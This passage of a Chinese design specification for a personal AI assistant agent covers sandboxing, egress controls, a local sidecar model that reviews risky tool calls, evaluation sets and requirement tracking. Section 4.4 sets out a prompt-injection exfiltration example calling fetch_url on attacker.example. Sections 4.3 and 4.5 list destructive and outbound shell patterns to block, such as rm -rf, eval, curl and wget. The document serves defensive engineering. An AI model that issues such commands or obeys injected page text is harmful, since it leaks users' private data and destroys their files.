   - **审批审计**：每次审批记录审批人、策略版本、动作快照、决定及理由，统一关联 `runId` 可按运行 ID 查询。
4. **层 4：本地 Ollama Sidecar 旁路风控与 Fail-Closed（`SEC-010`、`TLS-008`）**
   - 在执行高风险工具（特别是 Shell/容器外命令与写入）前，经 1A 公共层 `src/runtime/ollama-client.ts` 调用本地 Ollama 轻量模型（`qwen3-4b`，默认硬超时 **3000ms**，客户端执行 **$\le 1,750\text{ Token}$ 安全预算**与超长参数首尾截断，享有 §1.5 本地 Ollama 调度器最高优先级）做独立安全审查；
   - **严格上下文隔离**：Sidecar 仅接收结构化调用数据 `{tool, args, target_scope}`，**绝不读取主模型的自由对话与外部网页文本**，防止被间接提示注入话术策反；
   - **异常 Fail-Closed**：当本地 Ollama Sidecar 不可达、超时、返回非法结果，或前置策略钩子/授权状态不确定时，高风险操作一律 **fail-closed**（直接阻断或强制升级为人工两段式确认，绝不静默放行）；
   - 结合命令语义解析拦截变形危险命令（如 `find -exec rm`、`$(echo rm)`、`curl -o`）；连续被 Sidecar 拒绝触发熔断，交还人工裁决。

### 4.4 宿主侧外联出口管控（`PA-SEC-06`）

问题：Docker 沙箱默认断网，但 `web_search`、`fetch_url` 与 MCP 连接器运行在宿主机。例如模型读入一个含注入指令的网页后，调用 `fetch_url("https://attacker.example/?d=<笔记片段>")`，私有数据即被带出。私有数据、不可信内容与对外通信三者同时存在就构成外传通道，必须在出口处用代码拦截：

- **污染标记**：会话读入不可信外部内容（`fetch_url` 结果、外部 PDF/网页、MCP 返回、以及超长粘贴落盘的 `evidence/artifacts/` 文件）后，当前 `TaskRun` 置 `tainted`，显示在 `<agent_status>` 与 TUI；
- **出站参数检查**：`fetch_url`、`web_search` 与 MCP 外部调用发出前，确定性检查 URL 查询串、路径与请求体：长度上限、高熵串检测、与本会话已读私有内容（`knowledge/`、`evidence/`）的片段重合检测；命中即阻断并转层 3 两段式确认；
- **域名策略**：支持域名白名单/黑名单；`tainted` 状态下首次访问白名单外域名需人工确认；
- **只读抓取**：`fetch_url` 只允许 GET，不携带 Cookie 或凭证，不跟随到非 http(s) 协议的重定向；
- 拦截与放行记录写入 Trace，关联 `runId`。

### 4.5 宿主机命令执行策略（`PA-SEC-09`）

- **默认路由**：脚本、数据处理与通用 Shell 命令一律进入 Docker 沙箱（§5.1）。
- **宿主机白名单工具**：必须在宿主机执行的操作以专用工具暴露，不开放任意 Shell：`host_git`（限定 `knowledge/` 与任务工作目录，拒绝 `push --force` 与修改 remote）、`open_with_default_app`（只读打开交付物）、`clipboard_read`、`clipboard_write`；每个工具按 §4.1 声明风险等级。
- **Shell 选择与无 Docker 降级**：沙箱关闭或确需在宿主机执行任意命令时，统一使用 Git Bash，与 `pi` 原生 `bash` 工具在 Windows 上的行为一致；Git Bash 不可用时宿主任意命令通道 fail-closed（拒绝执行），由 `/doctor` 报告；按 `high_impact` 处理，强制走层 3 两段式确认与层 4 Sidecar（无 Docker 跑场景 B 时，首次执行前显式告知用户**宿主降级态下脚本具备宿主机联网能力，不再具备 `--network=none` 断网隔离**；允许对当前 `runId` 内同一工作目录的非破坏性脚本勾选“本轮免重复确认”，仅跳过层 3 弹窗、**每次仍强制经过层 4 Sidecar 审查**，且当脚本内容被新建/修改或命中高危/外联/越界/写受控区外特征时立即重新触发层 3 必审）。
- **Bash 语义检测**：识别 `rm -rf`、`eval`、`$(...)` / 反引号拼接、`curl` / `wget` 外联、`find -exec` 等高危模式；Git Bash 可直接调用 Windows 程序，因此对嵌套的 `powershell` / `pwsh` / `cmd /c` 调用一律按高危处理并展开其参数检测；工具边界统一处理 MSYS 路径转换（`/c/Users/...` 与 `C:\Users\...`），路径边界校验以转换后的 Windows 绝对路径为准；输入输出编码统一 UTF-8。

---

## 5. Coding Agent、Windows Docker 沙箱与交付规范（第 5 章）

### 5.1 Windows + Docker 代码执行沙箱

- **隔离形态**：代码执行与本地数据处理默认统一在 **Windows Docker 容器沙箱** 内运行（预构建含 `pandas`、`openpyxl`、`pymupdf`、`duckdb`、`sympy`、`matplotlib` 等常用库的数据分析镜像），绝不把 `python venv` 当作沙箱。实现层面通过 `DockerBashOperations` 注入 `pi` 导出的 `createBashToolDefinition(cwd, { operations })`，直接复用原生 `bash` 工具的 schema、流式输出与截断逻辑。
- **四条硬边界**：
  1. **挂载隔离**：`evidence/` 以只读卷挂载；仅挂载独立的任务可写工作区；宿主机 `~/.ssh`、系统敏感目录及环境变量中的 API Key/Token **绝不挂载或注入沙箱**；
  2. **网络出口默认断网**：容器默认 `--network=none`（切断“读私密数据 -> 注入外传”闭环），仅在人工明确授权时按需开放受控网络；
  3. **资源与超时护栏**：严格限制容器 CPU、内存、磁盘配额与单命令超时；超时时返回结构化错误及截断的最后输出，不静默杀死；
  4. **Windows 路径与编码规范**：统一在工具边界处理 Windows 宿主机路径与 Linux 容器卷路径的双向映射、UTF-8 编码与换行符一致，严禁向模型静默篡改内容。

### 5.2 代码作为元能力与验证闭环

- **禁止心算与手抄数据**：涉及计数、统计聚合、金额/日期计算、批量清洗时，强制在沙箱编写并运行 Python 脚本，不依赖 LLM 自然语言推算或抄写大表格。
- **验证驱动完成**：脚本写完不等于完成，必须实际运行并通过数据核对断言（行数、编码、空值、目标产物可读）才可交付。
- **代码化规则守门**：笔记格式校验、CSV 编码与精度检查等高频硬规则做成确定性校验脚本，写入最终产物前自动守门。

### 5.3 故障恢复策略

- 保留四层故障防护：**流式空闲看门狗（Watchdog）** 防流式静默卡死、直接复用 `pi` 原生 `RetrySettings` 实现瞬态 429/网络异常指数退避静默重试、**重复调用指纹检测** 防无进展死循环、**防死亡螺旋**（异常退出路径禁止再触发调 LLM 的后台钩子）。
- **重试与恢复防重入（`TLS-009`、`NFR-003`）**：瞬态重试与异常恢复必须结合副作用工具的幂等键与写前状态检查，保证重试过程不产生重复写盘、重复外部调用或破坏性叠加。
- **主模型不可用策略**：DeepSeek API 持续报错或限流重试耗尽后，**直接暂停并向用户明确报告错误与已尝试恢复动作**，不做跨厂商自动模型接管。

### 5.4 交付物、自检与工具沉淀

- **交付物默认形态**：复杂数据分析与调研汇报 **默认生成可本地浏览器直接打开的单文件交互式 HTML 报告**（由脚本直接将数据注入图表与可筛选表格，绕过 LLM 抄数），同时保留处理后的数据文件与 Markdown 笔记；PPT/视频制作等能力不内置，后续按独立 Skill 按需扩展。
- **一期内置两项自举/运维能力**：
  1. **`doctor` 自检命令**：确定性检查 DeepSeek API、可选云端 Rerank 与云端视觉 API、本地 Ollama（`qwen3-4b` Sidecar / `bge-m3` 向量化、`OLLAMA_MAX_LOADED_MODELS >= 2` 双模型驻留及本地直连绕过代理）、Git Bash 与 `python3`+`pymupdf`、`Intl.Segmenter('zh-CN')`、Docker 引擎与沙箱镜像、知识库 Git 状态、`state/writer.lock`、`state/state.sqlite` 完整性（支持损坏重建）、`distill_jobs` 健康度及本地索引完整性；疑难日志可交由 Agent 辅助诊断；
  2. **脚本沉淀为 Skill/工具**：跑通的高频数据处理脚本支持按指令整理为参数化脚本 + `SKILL.md`，经人工确认后归档复用。

---

## 6. 交互与异步运行时（第 6 章）

1. **一期：会话内异步 + 跨进程检查点恢复（纯文字 TUI）**
   - **取消式打断与队列式补充**：直接复用 `pi` 原生 `streamingBehavior: "steer" | "followUp"` 中断与排队机制；用户触发中止时，立刻取消流式推理或沙箱进程，并在轨迹中为未完成工具写入显式占位符（如 `[工具已被用户中断，未完成]`，严禁伪造成功），维持同步 API 格式合法；工具执行期间用户补充输入时由 `followUp` 队列在安全点（工具返回）按 `[未处理事件 i/N]` 编号批量注入，防模型只看最后一条；
   - **后台长命令监控**：提供 `monitor_shell` 异步监控长耗时容器命令，仅在完成、报错或命中关键输出时唤醒模型，避免轮询烧 token；
   - **长任务持久化与跨进程重启恢复（`ORC-003`、`UX-005`）**：将 `TaskRun` 状态、活跃 TODO、待审批快照与已完成步骤检查点持久化至本地状态文件；当 `pi` 进程意外退出或重启时，用户可通过历史运行入口查看状态，对可恢复任务从检查点安全续跑（结合幂等键防重入），对无法恢复的执行上下文（如已销毁的临时容器进程）明确标记不可恢复原因与已完成部分（状态置为 `partially_completed` 或 `failed`）。
   - **Headless 脚本模式（`PA-RUN-04`）**：复用 `pi` 的 print / JSON / RPC 运行模式，提供 `pi-assistant run --prompt <text> [--json] [--session <id>]` 供批处理脚本与 Windows 计划任务调用，输出最终结果、`runId` 与 `TaskRun` 终态（JSON 模式为结构化输出）；无人值守时任何需要人工审批或输入的步骤一律 fail-closed 拒绝，并以 `partially_completed` / `failed` 附原因退出，不挂起等待；进程退出码区分完成、部分完成、失败与预算超限。
2. **二期预留**：
   - 本地轻事件源（目录监听自动增量建 RAG 索引、Cron 定时任务、Windows 桌面 Toast 通知）；
   - 远程 IM/邮件多渠道（随场景 C）；
   - 网页/GUI 自动化（随场景 D）：遵循 **Playwright + DOM/无障碍树（SoM 结构化元素索引）** 优先，需要个人账号登录时强制 **人工接管登录（HITL Auth）** 复用会话令牌，不向 Agent 暴露明文密码。
3. **明确不做**：语音交互、机器人具身控制。

---

## 7. 评估体系与本地可观测性（第 7 章）

### 7.1 本地 RAG 混合检索召回率评估（一期标配验收）

- **黄金评测集**：从个人 1000+ Markdown/PDF 中抽样构建 **30–50 条真实查询**，覆盖 4 类难例：
  1. 精确术语/路径/代码符号（测 BM25）；
  2. 模糊概念/同义表达（测 `bge-m3` 语义）；
  3. 跨页/含指代的 PDF 片段（测切分 + 上下文前缀）；
  4. 跨会话冲突记忆（测 M2 情景记忆 `events/` 时间与 `op: "SUPERSEDE"` / `target_id` 排序）。
- **验收指标、初始门槛与消融**：确定性脚本自动输出 **`recall@5`、`recall@10`、`MRR`、`nDCG@10`、检索失败率（未进 Top-20）与延迟**，一键跑通四组消融对照（纯 BM25 / 纯向量 / 混合 RRF / 混合 + Rerank），用实测数据定参数。**初始验收门槛**（首轮实测后可按个人语料校准）：`recall@5 >= 0.80`、`recall@10 >= 0.90`，本地双路召回（不含云端 Rerank）P95 延迟 $\le 500\text{ms}$。

### 7.2 两层 Agent 回归评估集（复用 `packages/evals` Docker 环境）

1. **端到端回归集（初期 15–20 题）**：覆盖场景 A（整理笔记、补双链、留 PDF 页码出处）与场景 B（沙箱清洗数据、硬规则校验、生成单文件 HTML 报告），每次运行前重置容器环境，优先采用确定性代码断言终态。
2. **轨迹前缀边界集（初期 10–15 题）**：冻结历史上下文到关键决策点，验证下一步动作落在“可接受动作集合”且未触发“禁止动作”，重点覆盖：模糊需求先澄清、压缩后硬约束不丢、当前显式指令覆盖旧偏好、高危/越界操作触发确认。
3. **核心用户画像离线评测集**：构建包含显式声明、隐式线索、状态冲突、用户删除防复生与纯闲聊/假设/第三方负样本的黄金评测集，采用确定性校验 + 异源 LLM-as-a-Judge 自动化度量：**准确率（Precision）$\ge 92\%$**、**召回率（Recall）**、**负样本误写入率 $\le 3\%$**。
4. **指标口径与评判机制**：
   - 常规能力看 `Pass@1`；安全与核心纪律（不改只读区、不伪造出处）看 **`Pass^3`（连续 3 次 0 失误）**；
   - **评判分工**：能代码断言的绝不用 LLM；开放质量维度（摘要清晰度、HTML 可读性、是否清晰区分事实/推断/未验证假设等）采用 **多维度 Rubric + 幻觉一票否决（Veto）**，由 **非 DeepSeek 的异源模型担任 LLM-as-a-Judge**。

### 7.3 本机可观测性、成本护栏、留存与失败回流

- **本地 Trace 账本**：前台交互记录统一关联 `runId`（`MOD-007`、`SEC-009`），后台异步任务与独立命令关联 `jobId`（附 `sourceSessionId?` 与通道分类 `category`），记录每次会话与调用的输入/输出/思考 token、**DeepSeek Prompt Cache 命中率（初始目标：同会话未压缩/未切模式状态下第 2 轮起连续对话平均命中率 $\ge 70\%$）**、单轮与总耗时、工具成功率、RAG 召回明细、Sidecar 拦截与人工审批审计记录（含策略版本、动作快照与决定）及估算费用。
- **单次运行预算护栏（1A 落地）**：配置单次任务最大迭代轮次（`max_iterations`）、最大执行时长（`max_duration`）与单次费用/token 上限（`cost_or_token_limit`）及提醒阈值（不包含后台异步任务成本），达到上限后以 `budget_exceeded` 状态安全停止并输出已完成摘要，防异常循环烧钱。
- **长期预算与成本查询（`PA-EVAL-02`，1C）**：按自然日、自然月配置费用上限与提醒比例（如 80%），跨会话汇总前台交互与后台异步任务全部云端成本；触顶后拒绝启动新任务、同步暂停新拉起的后台云端任务（记 `paused_budget` 等次日恢复），进行中的任务以 `budget_exceeded` 安全停止；提供 `/cost [today|month|run <runId>]`，按模型、通道（主模型 / 后台异步 / 视觉 / Judge / 搜索）与任务汇总费用、token 与缓存命中率。
- **留存与清理（`SEC-011`、`NFR-008`）**：支持为 `evidence/traces/`、`evidence/artifacts/` 与 `state/backups/` 配置留存期限与清理命令，按期清理过期临时运行数据而不触碰 `knowledge/`。
- **失败回流（`/feedback`）**：使用中遇到翻车（漏约束、做错、“做对了但说错了”）时，执行 `/feedback <简述>` 标记当前轨迹，离线定位首个错误步骤并沉淀为新的轨迹前缀回归用例。

### 7.4 可消融架构与提示词快照

- **独立特性开关**：状态栏、C1/C2 压缩、Reranker、Sidecar 等核心模块均可通过配置独立开关，支持单变量配对消融验证（如核对压缩与 Prompt Cache 命中是否互相抵消）。
- **静态前缀快照**：支持确定性导出当前渲染后的完整 System Prompt 与工具清单快照纳入 Git，每次改动前后在回归集跑配对对比。

---

## 8. 模型后训练边界（第 8 章）

1. **明确不做主模型训练**：主模型能力提升完全走外部产物（知识库 + Skills + Harness 代码）与官方模型升级（通过第 7 章评估集验证切换），不引入 Mid-training、主模型 SFT 或 RL 训练栈。
2. **远期潜在方向（暂不实施）**：仅当未来积累数百条真实轨迹且 Prompt 调优触顶时，才考虑对本地 Ollama 专职小模型（如 Sidecar 分类器或记忆提取器）做轻量 LoRA 蒸馏。
3. **低成本数据契约预留**：第 7 章黄金评估集与日常轨迹目录物理隔离，防未来数据泄漏；带打断占位符的轨迹保留元数据标记。

---

## 9. 持续进化闭环（第 9 章）

### 9.1 三层外部进化载体

原始轨迹经结果验证、过程规则检查与 `/feedback` 评价后，跨多条成功/失败轨迹对照归纳，按性质路由到 3 类载体：
1. **行动经验文档（`knowledge/experience/*.md`）**：记录“在什么条件下怎么做、有哪些例外与坑”，必须附证据轨迹 ID 与验证时间；
2. **Skill / 流程模板最小补丁**：高频流程跑顺后沉淀为新 `SKILL.md`，或对已有 Skill 做带来源的 **最小 diff 补丁**（严禁整篇重写导致旧细节流失）；
3. **确定性脚本与校验器**：高度稳定重复的处理流程编译为带 **前置/后置检查** 的参数化脚本；前置检查不通过时自动回退给完整 Agent 重新处理。

### 9.2 在线/离线分离与手动复盘时机

- **双循环分离**：在线执行只追加不可变日志，严禁运行中静默改写正式 Skill、Prompt 或代码；进化统一在独立 Git 工作分支通过离线命令 **`/evolve`** 生成候选提案（附证据链、根因、最小 diff、预期影响）。
- **手动触发 `/evolve` 的三条时机**（系统仅在 TUI 做轻量提醒，始终由人工决定运行）：
  1. **固定周节奏**：每周一次（5–10 分钟）集中审阅候选进化提案；
  2. **累积阈值提示**：未处理 `/feedback` 或 HITL 拒绝累计达 **3–5 条**（或同类错误 ≥ 2 次）、同类脚本/流程手动跑顺 **≥ 3 次**、累计新会话达 **15–20 个**，或刚升级 DeepSeek 版本；
  3. **重大事故例外**：出现严重越界、数据险损或明显幻觉误导时，即时复盘并补充回归用例。

### 9.3 安全红线、效果跟踪与二期修剪

- **不可自改的可信根**：外部网页/PDF 内容严禁未经人审进入 Skill 或指令；进化模块无权修改安全护栏/Sidecar 规则、外联域名策略与用户钩子配置、第 7 章黄金评估集与断言脚本、以及主分支稳定版本；一期所有三类提案均须跑通 **边界集 + 保留集** 并经人工确认 diff 后合入 Git，随时一键回滚。
- **进化效果跟踪**：在本地 Trace 账本中统计新经验/Skill 的 **产物激活率** 与 **保留集无退化**，区分“写出来了”与“真正用上且有效”。
- **长期修剪体检（Curator，二期）**：定期识别长期 0 命中、重复或冲突的经验与 Skill，提出合并、归档或将全局规则下沉至领域 Skill 的清理提案。

---

## 10. 多 Agent 协作演进（第 10 章）

- **一期原则**：坚持 **纯单 Agent + Skills**，把单 Agent 架构、RAG、Docker 沙箱、评估与持续进化打磨稳定；纯角色流程切换优先通过 Skill 解决（不破 KV Cache）。
- **二期高价值多 Agent 模式**（仅在引入新信息增量或上下文隔离/并行收益显著时启用）：
  1. **管理者模式 + 上下文隔离**：主 Agent 派生短时只读子 Agent（`spawn_subagent` / `cancel_subagent`）并行消化多篇长 PDF 或大范围笔记检索，子 Agent 在独立上下文运行，仅回传精炼结构化结论与出处路径；支持父级取消级联终止；
  2. **Proposer-Reviewer 跨模态审核**：针对默认交付的单文件交互式 HTML，由独立 Reviewer 经无头浏览器渲染截图 + 云端视觉 API 审查排版与数据完整性，迭代 1–2 轮收敛（审核者只读不改代码）。
- **二期并发与风控约束**：
  - 不做去中心化 Swarm 接力、不做无外部反馈的同模型群聊辩论、不做 A2A；
  - 目录四区隔离（子 Agent 仅写私有 `/scratch/<id>`，写入共享区或 `knowledge/` 走主 Agent 汇总或 Git worktree / 乐观锁）；
  - **结论冲突升级（`ORC-007`）**：多个子 Agent 返回相互冲突的结论或证据不足时，主 Agent **严禁静默合并为单一确定结论**，必须并列呈现各方分歧及出处证据，升级交由用户裁决；
  - 硬限制最大并发数（≤ 3）与单子 Agent 步数/token 预算；核心架构、知识库结构与关键决策始终由人类掌控，防范理解债与认知投降。

---

## 11. 工程治理、非功能约束与需求追踪基线

### 11.1 非功能约束（NFR）

1. **离线可测试性（`NFR-007`）**：状态机、上下文压缩、双层记忆、RAG 切分与 RRF、目录/快照/DPAPI 凭证存储、Sidecar fail-closed、沙箱命令构造、异步恢复与进化可信根等关键模块，必须支持使用 Mock 模型、Mock Ollama 与 Mock 工具进行确定性单元测试，**无需外部 API 账号即可跑通核心测试集**。
2. **数据留存与清理策略（`SEC-011`、`NFR-008`）**：
   - `evidence/artifacts/`（大工具落盘）、`state/backups/`（写前快照）与 `evidence/traces/`（运行账本）均须配置可调留存期限（如默认 30–90 天）与显式清理命令，过期后按策略清理；
   - 清理策略严禁误删用户 `knowledge/` 知识库、已确认的 `profile` 与用户显式归档保留的记录。
3. **终端可访问性（`NFR-009`）**：`pi` TUI 主流程（输入、查看 TODO、两段式审批选择、打断与恢复）必须完全支持**纯键盘操作**，报错信息保持清晰可读，说明失败原因与建议恢复步骤。
4. **`pi` 底座版本锁定与升级回归（`NFR-010`）**：严格锁定所依赖的 `pi` 仓库/包版本并记录兼容性清单（`packages/*` 零源码改动）；每次升级 `pi` 底座前须核对 `ExtensionAPI` 与消息协议兼容性，并在升级后运行全量离线单测与第 7 章回归评估集，确保质量、安全与缓存命中率无退化。
5. **多实例并发写保护（`PA-NFR-02`）**：允许同时运行多个 `pi-assistant` 实例。所有共享可写知识与派生索引（`events/*.jsonl`、`profile/*.yaml`、`index/*`、Git 提交）由持 `state/writer.lock` 的单写者实例串行执行；1A/1B 锁文件记录 PID 与启动时间，按进程存活判过期，未持锁实例以只读记忆模式运行（异步写入任务入 `state/state.sqlite` 队列等待消费，且 `state.sqlite` 开启 `WAL + busy_timeout=5000`；`session_start` 或显式 `/memory` 写命令前检测原持锁 PID 已死亡时被动接管，仍存活则显式同步写返回 `LOCK_TIMEOUT`），1C 补齐后台心跳自动主从接管；JSONL 追加按单行原子写入，不静默丢写。
6. **数据格式版本与迁移（`PA-NFR-03`）**：Profile YAML、Events JSONL、`TaskRun` 检查点、审批票据、Trace 与索引 schema 均携带 `schema_version`；启动时检测版本，旧版本通过显式迁移命令 `/migrate` 升级（先备份后迁移，可回滚），未知的更高版本拒绝写入；`index/knowledge.sqlite` 与 `index/memory_index.sqlite` 内置 `index_meta` 表记录嵌入模型名称与版本、Rerank、分词与切分参数，任一变化时将向量索引标记失效并提示全量重建，禁止新旧向量混用（1B OCR 转写命中 `evidence/parsed_cache/` 零成本重切分）。
7. **核心用户画像与 1B 意图路由性能质量指标**：主链路画像读取延迟 $\le 10\text{ms}$（P99，进程内存缓存读取）；进程退出 `session_shutdown` 保证 $\le 100\text{ms}$ 完成任务持久化入队不阻塞退出，进程存活状态下的单批云端抽取与合并延迟 P95 $\le 5\text{s}$；`<user_profile>` 注入体积 $\le 1,500\text{ Tokens}$；核心画像准确率（Precision）$\ge 92\%$，纯闲聊/假设负样本误写入率 $\le 3\%$；1B `intent-router` 初始门槛：`hasProfileWriteSignal` 召回率 $\ge 90\%$，`untrustedExternalInput` 误伤正常指令率 $\le 5\%$。
8. **`pi` 仓库先查后建硬约束**：需求说明书中的所有功能点在设计与实现前，必须先检索 `pi` 仓库（`packages/*` 与内置 `extensions/`），确认无现成或相似实现后再行新建，并保留已核查路径与不可复用说明，避免重复实现。

### 11.2 需求编号与追踪矩阵

为便于开发拆分、测试映射与版本核对，核心需求统一采用 `PA-<领域>-<序号>` 唯一编号（括号内注明对应的通用 PRD 检查项），变更需求时同步记录变更原因、影响模块与验证更新：

| 需求编号 | 核心需求摘要 | 所属阶段 | 归属章节 | 验收方式 |
|---|---|---|---|---|
| `PA-RUN-01` | 双目录工作模型（Deny-list 绝对优先、统一 Windows 路径规范化与 `project_key = null` 规则）、`TaskRun` 精简状态机（含 `waiting_for_approval → cancelled` 且审批期间暂停 `max_duration` 计时）、单次运行预算护栏（25 轮/15m/费用或 token 任一触顶，C2 不计单次预算）、唯一 `runId`/后台 `jobId`、`partially_completed` 口径（含 `cancelled_todo`、`request_human_input` 确定性判定）、PID+启动时间孤儿收敛与标准 `endReason` 枚举（`MOD-007`/`PLN-006`） | 1A | §1.3–§1.4 / §7.3 | 状态流转、审批暂停计时、单次预算与崩溃收敛单测 + Trace 核查 |
| `PA-RUN-02` | DeepSeek 协议兼容（同轮/跨轮 `reasoning_content` 与思考/非思考互切 3 项实测）、`RetrySettings` 重试与前后台 429 独立退避让路、流式看门狗、主模型故障暂停报错 | 1A | §1.5 / §2.1 / §5.3 | 协议与异常注入单测 + TUI 实测 |
| `PA-CTX-01` | 替换 `pi` 默认 `preamble`/剔除默认 `docs`、静态前缀不可变与 6,000 Tokens 软预算、四步入口流水线（`input` 搬运图片附件与 TUI 剪贴板临时图路径 + `before_agent_start` `display: false` 状态块 + `context` 折叠 + `tool_result` 纯文本图片守卫）、`<agent_status>` 500 Tokens 首帧冻结（含 P3→P1 裁剪）+ 跳变尾注、TUI 实时 TODO 面板与提示词快照 | 1A | §2.1–§2.3 | 静态前缀哈希与体积/裁剪单测 + 缓存命中率（$\ge 70\%$）统计 |
| `PA-CTX-02` | CJK Token 估算、1A 原生 `usage`+overflow 兜底、C1（1A，仅豁免 `read` 其余全覆、防 `bash`/`grep` 读 `artifacts/` 套娃）/C2（1B，`turn_end`/`agent_before_settle` `CompactionEntryDraft` 同步触发、`maxSoftTokens = 60_000`、无收益 < 15% 冷却防抖）两层压缩、保真四件套（`SourceIndex` 校验全量/摘要 $\le 800$ Tokens 分离、`/pin` 分支持久化）、2 次熔断与重置、分支隔离默认字面量（排除思考块）的 `search_session_history` | 1A / 1B | §2.4 | 中文长上下文压缩保真、豁免、冷却防抖、熔断与硬窗兜底单测 |
| `PA-CTX-03` | 回答区分事实（附出处）、模型推断与未验证假设（`KNO-005`） | 1A | §2.2 / §3.3 | 提示词快照 + Judge Rubric 校验 |
| `PA-MEM-01` | 四区目录分离（`evidence/raw_docs/`、`knowledge/.gitignore`、`state.sqlite` 含 `active_sessions`/`runtime_flags`）、M1 核心画像 6 槽位 YAML（CJK `80/30 Tokens`、损坏降级、乐观并发）/ `suppressed.yaml`（ULID `id`）/ 归档、Append-Only JSONL Events（`UPDATE` 显式清空、`SUPERSEDE` 单条原子、`DELETE` 根 ID 最小字段、文件序重放）与单仓无分支更新（`notes/` 单轮新建 $\le 3$ 篇免审、`experience/` 全程强审、已有笔记单文件/`apply_note_changeset` 含 `base_sha256` TOCTOU 与失败回滚 Diff 确认） | 1A | §3.1–§3.2 / §3.4 | Schema/Reducer/乐观并发/Changeset TOCTOU 与回滚单测 + Git 回滚验证 |
| `PA-MEM-02` | 平铺 `evidence/sessions/`（原生 `/resume` 全库选择器 + 助理 `/sessions` 按 `project_key` 搜索/逻辑归档/禁删活跃或他实例占用会话的级联安全删除）、记忆 `/memory` 控制（含 `add\|edit` 提权、`lock\|unlock`、`undo` 单条 `mutation_id` 一致性校验、M1+M2 全局持久 `runtime_flags` 分层 `off`、`retry-failed`）与 1A `profile_revoke` 对话内同步撤回工具（`MEM-002`/`MEM-005`） | 1A | §2.1 / §3.2 / §3.4 | 命令交互、`profile_revoke` 防注入、防复生、锁边界与持久化单测 |
| `PA-MEM-03` | 指定目录（`notes/`/`experience/`/`raw_docs/`）1000+ Markdown/TXT（BOM/UTF-8/GB18030 解码、`ENCODING_ERROR`）/PDF（1A `python3+pymupdf` 依赖与加密/扫描/混合 PDF 检测）结构感知切分（含超大原子块续块）、`_index.md` 标记区自动维护、写后单文件即时 FTS5 同步并同事务清旧向量、单库 SQLite 混合 RAG（`sqlite-vec` 预过滤核查+FTS5 去停用词 `OR`+`bm25()`+`bge-m3`+云端 Rerank 3 秒回退+Ollama 离线 FTS5 降级+`source_doc` 单/数组同源席位限流+`experience/` 全阶段整篇入库+默认 `type: "all"`） | 1A | §3.3 | 增量/写后清向量、FTS5 `OR`、解码/混合 PDF/降级单测 + 黄金集消融（`recall@5 >= 0.80`、`recall@10 >= 0.90`） |
| `PA-TLS-01` | 工具元数据/风险分级校验、健康状态、单工具分层停用（拦截即时生效/Schema 下个会话生效）与 MCP 权限查看/撤销（`TLS-001/007`/`SEC-012`） | 一期 | §1.6 / §4.1–§4.2 | 注册拦截、分层停用与撤销调用单测 |
| `PA-TLS-02` | `analyze_visual` 云端视觉分析与媒体格式/大小/页数上限控制（`MM-004`） | 1B | §4.1 | 超限拒绝单测 + PDF 图表实测 |
| `PA-TLS-03` | 工具延迟加载与混合检索：复用 `pi` 原生 `deferred` / `toolsAdded` / `tool_search`、MCP 强制延迟、极简命名空间目录、L0/L1/L2 分级（`Bm25Ranker` + `bge-m3` RRF）、停用/撤销剔除与空搜熔断 | 1B | §4.2 | 延迟加载、L1/L2 排序、黏性与剔除/熔断单测 |
| `PA-SEC-01` | 路径边界校验（Deny-list 绝对优先）、写前快照/Git 回滚与写后 Linter/YAML/双链自动验证 | 一期 | §1.3 / §4.3 | 越界拒绝、回滚与写后校验单测 |
| `PA-SEC-02` | 两段式审批绑定具体动作+参数快照（变参重审）与按 `runId` 留存审计（`SEC-004`/`SEC-009`） | 一期 | §4.3 | 篡改参数失效单测 + 审计查询验证 |
| `PA-SEC-03` | 上下文隔离的本地 Ollama Sidecar（1A 公共 `ollama-client.ts`、$\le 1,750$ 安全预算、3000ms 超时、最高调度优先级）与安全异常 **fail-closed** 规则（`SEC-010`/`TLS-008`） | 一期 | §1.5 / §4.3 | 上下文隔离与 Sidecar 断连阻断单测 |
| `PA-SEC-04` | ~~文本层明文凭证扫描与脱敏~~（**已取消**：个人自用移除所有文本层凭证扫描/`[REDACTED]` 脱敏需求，仅保留 `PA-SEC-08` 系统 API Key DPAPI 存储与子进程环境变量隔离） | 已取消 | §3.4 | — |
| `PA-SEC-05` | 副作用工具幂等键/防重入保护与 Windows Docker 断网只读沙箱（含无 Docker 场景 B 宿主受控降级及有网告知）（`TLS-009`/`NFR-003`） | 一期 | §3.5 / §4.1 / §4.5 / §5.1 / §5.3 | 重试防重入单测 + 容器边界与降级实测 |
| `PA-ASY-01` | 会话内安全打断占位符、队列编号补充、`monitor_shell` 与跨进程任务检查点恢复（`ORC-003`/`UX-005`） | 1B | §6 | 中断协议合法性、队列与重启恢复单测 |
| `PA-EVAL-01` | RAG 消融评估（初始门槛）、E2E/轨迹前缀回归集（`Pass^3`）、异源 Judge Veto、Trace 与 `/feedback` | 1C | §7 | 自动化评估流水线 + 回归验证 |
| `PA-EVO-01` | 数据隔离契约、手动 `/evolve` 离线三类提案、不可自改可信根与产物激活率跟踪 | 1C | §8–§9 | 数据契约、可信根拦截与回归验证 |
| `PA-NFR-01` | 离线 Mock 测试、留存期清理、纯键盘 TUI 与 `pi` 版本锁定升级回归（`NFR-007~010`/`SEC-011`） | 1A–1C | §11.1 | 无网单测 + 清理验证 + 升级回归清单 |
| `PA-RUN-03` | `todo` 按 `taskId` 隔离、`parentRunId` 续跑继承未结 `taskId` 与全项验收、`verify_cmd` 标完成时同步执行自纠与写后回归复跑、`verify: "human"` 跨轮更新、`cancelled_todo` 与 `completed` 前逐条核对、开启新 `taskId` 时旧任务未完成条目由 Harness 收口为 `superseded` | 1A | §1.4 | 未满足条件/模型取消/续跑漏检（含超预算、中止、崩溃后续跑）拒绝 `completed`、`superseded` 收口与 `cancelled_by` 区分、安全边界单测 |
| `PA-RUN-04` | Headless 脚本模式（print/JSON/RPC）、无人值守审批 fail-closed 与退出码 | 1C | §6 | CLI 模式单测 + 审批拒绝验证 |
| `PA-RUN-05` | 优先同模型 `/thinking`（兼容 `/model`）切换思考/参数兼容、1A 公共 `ollama-client.ts` 与 `OLLAMA_MAX_LOADED_MODELS >= 2`、`session_shutdown` 按 `reason` 分流显存释放、4 级调度器、辅助模型确定性路由、前后台 429 独立退避让路、配置损坏诊断放行/工作区禁覆安全根与窗口/价格表配置 | 1A | §1.5–§1.6 | 路由、调度让路、分流释显存、代理绕过与配置校验单测 |
